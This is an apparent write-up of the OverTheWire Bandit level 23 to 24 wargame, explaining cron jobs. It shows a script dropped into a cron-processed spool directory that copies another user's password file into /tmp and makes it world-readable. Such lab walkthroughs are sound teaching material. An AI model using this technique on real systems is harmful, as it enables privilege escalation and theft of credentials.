##### Level Goal

A program is running automatically at regular intervals using **cron**, the time-based job scheduler. Look in `/etc/cron.d/` for the configuration and identify the command being executed.

**Note:** This level requires creating your first shell script.

##### Step 1: Login and Explore Cron Configuration

Login to Bandit23:

```bash
ssh bandit23@bandit.labs.overthewire.org -p 2220
```

Navigate to the cron directory:

```bash
cd /etc/cron.d/
```

List the files:

```bash
ls -la
```

Read the Bandit24 cron configuration:

```bash
cat cronjob_bandit24
```

Output:

```bash
@reboot bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
* * * * * bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
```

This tells us that the script runs automatically every minute as the `bandit24` user.

##### Step 2: Read the Bash Script

Read the script:

```bash
cat /usr/bin/cronjob_bandit24.sh
```

Output:

```bash
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit

echo "Executing and deleting all scripts in /var/spool/$myname/foo:"

for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
done
```

**Important findings:**

- The script checks `/var/spool/bandit24/foo`.
- It executes regular files owned by `bandit23`.
- It executes those files as `bandit24`.
- It deletes the files after processing them.

##### Step 3: Check Directory Permissions and Create a Bash Script

First, check the directory permissions:

```bash
ls -ld /var/spool/bandit24/foo
```

Output:

```text
drwxrwx-wx 5 root bandit24 ...
```

This shows that other users have write and execute permissions, allowing us to place a file inside the directory.

Go to the home directory:

```bash
cd ~
```

Create a new Bash script:

```bash
nano /tmp/getpass.sh
```

Write the following commands inside the file:

```bash
#!/bin/bash

cat /etc/bandit_pass/bandit24 > /tmp/bandit24_password
chmod 644 /tmp/bandit24_password
```

Save and exit Nano.

Make the script executable:

```bash
chmod +x /tmp/getpass.sh
```

##### Step 4: Copy the Script into the Cron Directory

Copy the script into the directory monitored by the cron job:

```bash
cp /tmp/getpass.sh /var/spool/bandit24/foo/
```

The cron job will automatically detect and execute the script as `bandit24`.

It will then remove the submitted script from the directory.

##### Step 5: Read the Password

Wait for the cron job to execute, then read the output file:

```bash
cat /tmp/bandit24_password
```

Successfully obtained the Bandit24 password!

##### What I Learned

- **Cron Jobs:** Automatically execute commands at scheduled intervals.
- **Bash Scripting:** Create and execute automated shell commands.
- **File Ownership:** Check file ownership using `stat`.
- **Linux Permissions:** Understand directory write and execute permissions.
- **`chmod +x`:** Make a script executable.
- **`cp`:** Copy files between directories.
- **Privilege Escalation:** Execute a script with another user's privileges through a scheduled task.
